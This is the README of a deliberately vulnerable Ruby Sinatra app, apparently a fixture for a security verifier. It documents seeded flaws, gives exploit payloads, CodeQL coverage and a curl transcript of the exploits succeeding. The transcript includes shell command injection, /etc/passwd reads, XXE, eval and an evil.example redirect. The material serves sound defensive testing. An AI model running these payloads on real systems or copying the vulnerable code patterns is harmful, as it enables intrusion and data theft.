# ruby-vulnapp

Deliberately vulnerable Sinatra service: a fixture for the spector verifier. **Never deploy.**

- `app.rb`: a modular Sinatra app (`class VulnApp < Sinatra::Base`) and four plain Rack
  endpoints, served together by one `Rack::Builder` on WEBrick. `views/` holds the two ERB
  templates of the XSS routes. `public/` is the served directory.
- `Gemfile` pins every direct gem, and `Gemfile.lock` pins the transitive ones. Every
  version was released at least two weeks before 2026-12-17: sinatra 4.2.2 (2026-11-17),
  rack-protection 4.2.2 (2026-11-17), rack 3.2.9 (2026-11-20), rack-session 2.1.2,
  mustermann 3.1.1, tilt 2.10.0 (2026-12-01), rackup 2.3.1, webrick 1.9.2, erubi 1.13.1,
  excon 1.12.0 (2026-11-10), nokogiri 1.19.7 (2026-11-02), sqlite3 2.10.2 (2026-10-26),
  rexml 3.4.4, base64 0.3.0, logger 1.7.0, racc 1.8.1. The lock lists the precompiled
  nokogiri and sqlite3 gems (Linux gnu/musl on x86_64, aarch64 and arm, plus macOS), so
  nothing is compiled.
- SQLite is the `sqlite3` gem: an in-memory database seeded with `alice` and `bob`.
- It listens on `$HOST:$PORT`. By default that is `0.0.0.0:8080`.
- Paths are relative to the start directory: it reads `public/`.
- It needs Ruby 3.2 or later (nokogiri 1.19 and sqlite3 2.10 require it). It was validated on
  Ruby 3.3.14 (`ruby:3.3-bookworm`, aarch64).

Install and run:

```sh
bundle config set --local frozen true
bundle install
cd /app && PORT=8080 bundle exec ruby app.rb      # HOST unset: binds 0.0.0.0
```

The server is ready once WEBrick prints `INFO  Rackup::Handler::WEBrick::Server#start: pid=…
port=8080` (stderr), a second or two after start. Each request is logged to stderr, by
WEBrick and by `Rack::CommonLogger`.

Settings that matter to a verifier: Sinatra runs in `production` with `show_exceptions` off,
so an unhandled error is a generic 500. `host_authorization` allows any `Host` header
(Sinatra's development default refuses host names such as a container name). Rackup's
`deployment` environment adds no `Rack::Lint` and no exception page.

### Why the app is shaped this way (CodeQL's Ruby model)

- CodeQL models Sinatra only in its modular form (a subclass of `Sinatra::Base`). Request
  input is `params` read inside a route or filter block, and nothing else: not
  `request.body`, and not `params` read in a helper. Every input here is a query or form
  parameter for that reason.
- CodeQL does **not** model Sinatra's `redirect` or a route's return value as an HTTP
  response. `/redirect` and `/trace` are real flaws that CodeQL does not report. The same
  flaws exist as plain Rack endpoints (`/rack/redirect`, `/rack/trace`: `call(env)`
  returning `[status, headers, body]`, with `Rack::Request#params` as input), and those are
  reported.
- XSS goes through ERB templates: `erb :hello, locals: {name: params[:name]}`. CodeQL
  follows `locals:` into the template and reports a raw `<%== name %>`. Erubi with
  `set :erb, escape_html: true` gives the same meaning at runtime: `<%= %>` escapes,
  `<%== %>` does not.
- `rb/xxe` recognises only Nokogiri's `parse` calls (`Nokogiri::XML::Document.parse`), not the
  `Nokogiri::XML(...)` shorthand.
- `rb/request-forgery` loses the taint at `URI(...)` and `URI.parse(...)`, which have no taint
  summary, so `Net::HTTP.get_response(URI(url))` is not reported. `/fetch` uses
  `Excon.get(url)`, which is.
- Ruby 3.2+ memoizes regex matching. `/\A(a+)+\z/` runs in linear time there
  (`Regexp.linear_time?` is true, and 26 `a`s + `!` take 0.000 s). `/redos` adds an optional
  back-reference, `/\A(a+)+\1?\z/`, which turns the cache off. With it the match backtracks
  exponentially, and CodeQL still reports it.

## Routes

`$P` is the traversal prefix `../../../../../../`. A "nonce" is a fresh random marker for
each run. GET inputs are query parameters. POST inputs are form fields
(`application/x-www-form-urlencoded`).

| Route | Input (where) | Class | Exploit | Oracle (proof) | Safe twin |
|---|---|---|---|---|---|
| `GET /files` | `name`, `File.join("public", name)` | CWE-22 read | `name=$P` + `etc/passwd` | the outside file's content (`root:x:0:0:`) | `GET /safe/files` |
| `GET /ping` | `host`, to `Open3.capture2e("echo pinging " + host)` (shell) | CWE-78 | `host=x; id` | `uid=` in the body | `GET /safe/ping` |
| `GET /users` | `name`, interpolated into SQL | CWE-89 | `' UNION SELECT secret FROM users--` (or `' OR '1'='1`) | `alice-secret` appears (or both users) | `GET /safe/users` |
| `GET /fetch` | `url`, to `Excon.get` | CWE-918 | `url=http://<marker>/<nonce>` | the marker records the request, and the body is the marker's | `GET /safe/fetch` |
| `GET /hello` | `name`, ERB `<%== name %>` (raw) | CWE-79 | `name=<script>alert(<nonce>)</script>` | the tag is unescaped in the `text/html` body | `GET /safe/hello` |
| `GET /ssti` | `tpl`, to `ERB.new(tpl).result` | CWE-1336 SSTI | `tpl=<%= 7*191 %>`, or ``tpl=<%= `id` %>`` | `1337` (not in the payload), or `uid=` | `GET /safe/ssti` |
| `POST /xxe` | `xml` (form), `Document.parse` with `noent` and `dtdload` | CWE-611 | `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>` | `parsed: <the container's /etc/hostname>`, or `root:x:0:0:` for `/etc/passwd` | `POST /safe/xxe` |
| `GET /xpath` | `name`, interpolated into a REXML XPath `//user[name='…']/role` | CWE-643 | `name=x'] \| //secret \| //user[name='x` (or `' or '1'='1`) | `xpath-secret-5150` (or both roles) | `GET /safe/xpath` |
| `GET /redirect` | `next`, to Sinatra `redirect` | CWE-601 | `next=https://evil.example/<nonce>` | 302, `Location: https://evil.example/<nonce>` | `GET /safe/redirect` |
| `GET /rack/redirect` | `next` (`Rack::Request#params`), to the `location` header of a Rack triple | CWE-601 | same | same | `GET /rack/safe/redirect` |
| `GET /eval` | `expr`, to `eval` | CWE-94 | `expr=7*191`, `expr=File.write('/tmp/<nonce>', (7*191).to_s)`, ``expr=`id` `` | `1337`, the file holds `1337`, `uid=` | `GET /safe/eval` |
| `POST /yaml` | `doc` (form), to `YAML.unsafe_load` | CWE-502 | `--- !ruby/object:Gem::Version` / `version: "13.37"` | `#<Gem::Version "13.37">`: an object of a class the input named | `POST /safe/yaml` |
| `POST /marshal` | `data` (form, base64), to `Marshal.load` | CWE-502 | `Marshal.dump(Gem::Version.new("13.37"))`, base64 | `#<Gem::Version "13.37">` | `POST /safe/marshal` |
| `GET /redos` | `s`, to `/\A(a+)+\1?\z/` | CWE-1333 | `s=` 20…26 × `a` + `!` | time grows ~×2.5 per two added `a` (26 → ~1.2 s) | `GET /safe/redos` |
| `GET /regex` | `pattern`, to `Regexp.new` | CWE-730 | `pattern=.` or `^(c\|m)` | all four names, or `carol mallory` | `GET /safe/regex` |
| `GET /trace` | `n` (`100 / Integer(n)`) | CWE-209 | `n=0` (or `n=x`) | 500, `ZeroDivisionError: divided by 0` and `app.rb:<line>:in …` backtrace lines | `GET /safe/trace` |
| `GET /rack/trace` | `n` (`Rack::Request#params`) | CWE-209 | `n=0` | same, from the Rack endpoint | `GET /rack/safe/trace` |

Safe twins are true negatives. Each one must come out `not-reproduced`:

| Safe route | Defence | Expected response to the exploit |
|---|---|---|
| `GET /safe/files?name=` | `File.expand_path` + `realpath` must stay under `realpath(public)/` | 403 `forbidden`. `hello.txt` gives 200. |
| `GET /safe/ping?host=` | `Open3.capture2e("echo", "pinging", host)`, no shell | 200, the payload echoed literally, no `uid=` |
| `GET /safe/users?name=` | bound parameter (`?`) | 200, empty |
| `GET /safe/fetch?url=` | `URI::HTTP` (http/https) and host in {example.com, www.example.com}. Excon does not follow redirects. | 403 `host not allowed` |
| `GET /safe/hello?name=` | ERB `<%= name %>` (escaped) | 200, `&lt;script&gt;…` |
| `GET /safe/ssti?tpl=` | constant template `<%= tpl %>` with `result_with_hash` | 200, `<%= 7*191 %>` literally |
| `POST /safe/xxe` | default parse options (no `noent`, no `dtdload`, `nonet`) plus `strict` | 200, `parsed: ` (empty: the entity is not substituted) |
| `GET /safe/xpath?name=` | XPath variable `$name` (`REXML::XPath.match(doc, path, nil, {"name" => …})`) | 200, empty. `alice` gives `user`. |
| `GET /safe/redirect?next=` | only a local path: no scheme, no host, starts with `/`, not `//`, no `\` | 400 `redirect refused` |
| `GET /rack/safe/redirect?next=` | the same check | 400 `redirect refused`. `/health` gives 302 (WEBrick makes the `Location` absolute: `http://<host>:8080/health`). |
| `GET /safe/eval?expr=` | `JSON.parse` (JSON literals only) | 400 `not a JSON literal`. `[1, 2]` gives `[1, 2]`. |
| `POST /safe/yaml` | `YAML.safe_load` | 400 `refused: Psych::DisallowedClass: Tried to load unspecified class: Gem::Version` |
| `POST /safe/marshal` | the same base64 body read as JSON | 400 `not a base64 JSON document` |
| `GET /safe/redos?s=` | `/\Aa+\z/` (the same language, linear) | 200 in a few ms |
| `GET /safe/regex?pattern=` | `Regexp.escape` | 200, empty for `.`. `bo` gives `bob`. |
| `GET /safe/trace?n=`, `GET /rack/safe/trace?n=` | backtrace to stderr, generic body | 500 `internal error` |

### Notes for oracles

- **SSTI:** the safe twin echoes the payload back, so look for the product (`1337`), which
  the payload does not contain.
- **XXE:** `/etc/hostname` in a container holds the container id. Compare it with
  `docker exec <app> cat /etc/hostname`. The XML goes in the form field `xml`, not the raw
  body.
- **Deserialization:** the evidence is the instantiation of a class the input names
  (`Gem::Version`, always loaded with RubyGems) where only plain data was expected. No
  code-execution gadget chain is included: Ruby's chains depend on the RubyGems version. For
  `/marshal`, `data` is the base64 of the Marshal stream (`pack("m0")`).
- **ReDoS:** WEBrick refuses request lines longer than about 2 KB (414), so long inputs must
  stay under that. The exponential route needs only about 26 characters. On PGX, 20 → 39 ms,
  24 → 0.45 s, 26 → 1.2 s. WEBrick serves each request on its own thread.
- **Stack trace:** the backtrace names `app.rb` and the line (`app.rb:349:in 'block in
  <class:VulnApp>'` for the Sinatra route, `app.rb:385:in 'call'` for the Rack one).
- **Open redirect:** a relative `Location` is made absolute by WEBrick, so a "same-site"
  check must compare the host, not the string prefix.

## CodeQL coverage

Scanned with the adapter's static scan (CodeQL 2.27.7, `ruby-security-extended.qls`,
`bin-canary/codeql-spector scan . --language ruby --scan-runtime docker --codeql-query-test`)
on PGX, 2026-12-17: **16 results** in all, and the adapter's JSON report lists the same 16
findings. The two experimental queries were run separately with
`--suite codeql/ruby-queries:experimental/<dir>/<Query>.ql`. Line numbers refer to this
`app.rb`.

| Route | CodeQL rule | Alert raised (default suite) | Where | Adapter class |
|---|---|---|---|---|
| `GET /files` | `rb/path-injection` | yes | app.rb:127 | path-traversal |
| `GET /ping` | `rb/command-line-injection` | yes | app.rb:144 | command-injection |
| `GET /users` | `rb/sql-injection` | yes | app.rb:158 | sql-injection |
| `GET /fetch` | `rb/request-forgery` | yes (after switching from `Net::HTTP.get_response(URI(url))`, which raised nothing, to Excon) | app.rb:180 | ssrf |
| `GET /hello` | `rb/reflected-xss` | yes | views/hello.erb:1 | xss |
| `GET /ssti` | `rb/server-side-template-injection` | **no**: the query is experimental and not in the suite. Run explicitly it reports app.rb:211. | (app.rb:211) | – |
| `POST /xxe` | `rb/xxe` | yes (after switching from `Nokogiri::XML(...)`, which raised nothing, to `Document.parse`) | app.rb:227 | xxe |
| `GET /xpath` | `rb/xpath-injection` | **no**: the query is experimental and not in the suite. Run explicitly it reports app.rb:248. | (app.rb:248) | – |
| `GET /redirect` | `rb/url-redirection` | **no**: Sinatra's `redirect` is not modeled | – | – |
| `GET /rack/redirect` | `rb/url-redirection` | yes | app.rb:367 | url-redirection |
| `GET /eval` | `rb/code-injection` | yes | app.rb:279 | code-injection |
| `POST /yaml` | `rb/unsafe-deserialization` | yes | app.rb:293 | deserialization |
| `POST /marshal` | `rb/unsafe-deserialization` | yes | app.rb:307 | deserialization |
| `GET /redos` | `rb/redos` and `rb/polynomial-redos` | yes (both) | app.rb:323 | redos |
| `GET /regex` | `rb/regexp-injection` | yes | app.rb:333 | regex-injection |
| `GET /trace` | `rb/stack-trace-exposure` | **no**: a Sinatra route's return value is not modeled as a response body | – | – |
| `GET /rack/trace` | `rb/stack-trace-exposure` | yes | app.rb:387 | stack-trace-exposure |

Alerts on safe twins. These are true negatives that CodeQL still reports, and the verifier
must refuse them:

| Location | Rule | Why |
|---|---|---|
| `GET /safe/fetch` (app.rb:192) | `rb/request-forgery` | the `Guard.allowed_url?` allow-list is not a recognised sanitizer |
| `GET /rack/safe/redirect` (app.rb:377) | `rb/url-redirection` | the `Guard.local_path?` check is not recognised |

## Transcript

Recorded on PGX on 2026-12-17. The app (`ruby:3.3-bookworm`), python-vulnapp-extra (used as
an internal HTTP service for the SSRF proof) and a client container shared one Docker
network. `curl` ran in the client, and `docker` lines ran on the host.
`R=http://fix2-py-rb:8080`.

```text
# --- inherited classes: path traversal, command injection, SQL injection, SSRF, XSS ---
$ curl -s "$R/files?name=../../../../../../etc/passwd" | head -1
root:x:0:0:root:/root:/bin/bash

$ curl -s "$R/safe/files?name=../../../../../../etc/passwd"
forbidden

$ curl -s "$R/safe/files?name=hello.txt"
hello from ruby-vulnapp

$ curl -s -G "$R/ping" --data-urlencode "host=x; id"
pinging x
uid=0(root) gid=0(root) groups=0(root)

$ curl -s -G "$R/safe/ping" --data-urlencode "host=x; id"
pinging x; id

$ curl -s -G "$R/users" --data-urlencode "name=' UNION SELECT secret FROM users--"
alice-secret
bob-secret

$ curl -s -G "$R/safe/users" --data-urlencode "name=' UNION SELECT secret FROM users--"

$ curl -s -G "$R/fetch" --data-urlencode "url=http://fix2-py-app:8080/files?name=hello.txt"
hello from python-vulnapp

$ curl -s -G "$R/safe/fetch" --data-urlencode "url=http://fix2-py-app:8080/files?name=hello.txt"
host not allowed

$ curl -s -G "$R/hello" --data-urlencode "name=<script>alert(1337)</script>"
<p>Hello, <script>alert(1337)</script>!</p>

$ curl -s -G "$R/safe/hello" --data-urlencode "name=<script>alert(1337)</script>"
<p>Hello, &lt;script&gt;alert(1337)&lt;/script&gt;!</p>


# --- 1. SSTI (ERB) ---
$ curl -s -G "$R/ssti" --data-urlencode "tpl=<%= 7*191 %>"; echo
1337

$ curl -s -G "$R/ssti" --data-urlencode 'tpl=<%= `id` %>'
uid=0(root) gid=0(root) groups=0(root)

$ curl -s -G "$R/safe/ssti" --data-urlencode "tpl=<%= 7*191 %>"; echo
<%= 7*191 %>


# --- 2. XXE (Nokogiri NOENT|DTDLOAD) ---
$ docker exec fix2-py-rb cat /etc/hostname
e12070bb5f64

$ curl -s --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>' "$R/xxe"
parsed: e12070bb5f64


$ curl -s --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' "$R/xxe" | head -2
parsed: root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin

$ curl -s --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>' "$R/safe/xxe"
parsed: 


# --- 3. XPath injection (REXML) ---
$ curl -s -G "$R/xpath" --data-urlencode "name=alice"
user

$ curl -s -G "$R/xpath" --data-urlencode "name=' or '1'='1"
user
auditor

$ curl -s -G "$R/xpath" --data-urlencode "name=x'] | //secret | //user[name='x"
xpath-secret-5150

$ curl -s -G "$R/safe/xpath" --data-urlencode "name=x'] | //secret | //user[name='x"

$ curl -s -G "$R/safe/xpath" --data-urlencode "name=alice"
user


# --- 4. Open redirect (Sinatra redirect, and the Rack endpoint) ---
$ curl -s -o /dev/null -D - -G "$R/redirect" --data-urlencode "next=https://evil.example/landing" | tr -d "\r" | grep -i -E "^(HTTP|location)"
HTTP/1.1 302 Found
Location: https://evil.example/landing

$ curl -s -D - -G "$R/safe/redirect" --data-urlencode "next=https://evil.example/landing" | tr -d "\r" | grep -i -E "^(HTTP|location)|refused"
HTTP/1.1 400 Bad Request
redirect refused

$ curl -s -o /dev/null -D - -G "$R/rack/redirect" --data-urlencode "next=https://evil.example/landing" | tr -d "\r" | grep -i -E "^(HTTP|location)"
HTTP/1.1 302 Found
Location: https://evil.example/landing

$ curl -s -D - -G "$R/rack/safe/redirect" --data-urlencode "next=//evil.example/landing" | tr -d "\r" | grep -i -E "^(HTTP|location)|refused"
HTTP/1.1 400 Bad Request
redirect refused

$ curl -s -o /dev/null -D - -G "$R/rack/safe/redirect" --data-urlencode "next=/health" | tr -d "\r" | grep -i -E "^(HTTP|location)"
HTTP/1.1 302 Found
Location: http://fix2-py-rb:8080/health


# --- 6. Code injection ---
$ curl -s -G "$R/eval" --data-urlencode "expr=7*191"
1337

$ curl -s -G "$R/eval" --data-urlencode "expr=File.write('/tmp/eval-proof', (7*191).to_s)"
4

$ docker exec fix2-py-rb cat /tmp/eval-proof; echo
1337

$ curl -s -G "$R/eval" --data-urlencode 'expr=`id`'
uid=0(root) gid=0(root) groups=0(root)


$ curl -s -G "$R/safe/eval" --data-urlencode "expr=7*191"
not a JSON literal

$ curl -s -G "$R/safe/eval" --data-urlencode "expr=[1, 2]"
[1, 2]


# --- 7. Unsafe deserialization (YAML.unsafe_load, Marshal.load) ---
$ printf -- '--- !ruby/object:Gem::Version\nversion: "13.37"\n' | curl -s --data-urlencode "doc@-" "$R/yaml"
#<Gem::Version "13.37">

$ printf -- '--- !ruby/object:Gem::Version\nversion: "13.37"\n' | curl -s --data-urlencode "doc@-" "$R/safe/yaml"
refused: Psych::DisallowedClass: Tried to load unspecified class: Gem::Version

$ M=$(docker exec fix2-py-rb ruby -e 'print [Marshal.dump(Gem::Version.new("13.37"))].pack("m0")'); echo "$M"
BAhVOhFHZW06OlZlcnNpb25bBkkiCjEzLjM3BjoGRVQ=

$ curl -s --data-urlencode "data=$M" "$R/marshal"
#<Gem::Version "13.37">

$ curl -s --data-urlencode "data=$M" "$R/safe/marshal"
not a base64 JSON document


# --- 9. ReDoS and regex injection ---
$ for n in 20 22 24 26; do printf "n=%s " $n; curl -s -o /dev/null -w "%{http_code} %{time_total}s\n" "$R/redos?s=$(printf "a%.0s" $(seq 1 $n))!"; done
n=20 200 0.038817s
n=22 200 0.085439s
n=24 200 0.450008s
n=26 200 1.173109s

$ for n in 26 2000; do printf "n=%s " $n; curl -s -o /dev/null -w "%{http_code} %{time_total}s\n" "$R/safe/redos?s=$(printf "a%.0s" $(seq 1 $n))!"; done
n=26 200 0.008153s
n=2000 200 0.003109s

$ curl -s -G "$R/regex" --data-urlencode "pattern=."
alice
bob
carol
mallory

$ curl -s -G "$R/regex" --data-urlencode "pattern=^(c|m)"
carol
mallory

$ curl -s -G "$R/safe/regex" --data-urlencode "pattern=."

$ curl -s -G "$R/safe/regex" --data-urlencode "pattern=bo"
bob


# --- 10. Stack-trace exposure (Sinatra route, and the Rack endpoint) ---
$ curl -s -w "[%{http_code}]\n" "$R/trace?n=0" | sed -n "1,3p;\$p"
ZeroDivisionError: divided by 0
app.rb:349:in `/'
app.rb:349:in `block in <class:VulnApp>'
[500]

$ curl -s -w "[%{http_code}]\n" "$R/safe/trace?n=0"
internal error
[500]

$ curl -s -w "[%{http_code}]\n" "$R/rack/trace?n=0" | sed -n "1,3p;\$p"
ZeroDivisionError: divided by 0
app.rb:385:in `/'
app.rb:385:in `call'
[500]

$ curl -s -w "[%{http_code}]\n" "$R/rack/safe/trace?n=0"
internal error
[500]
```
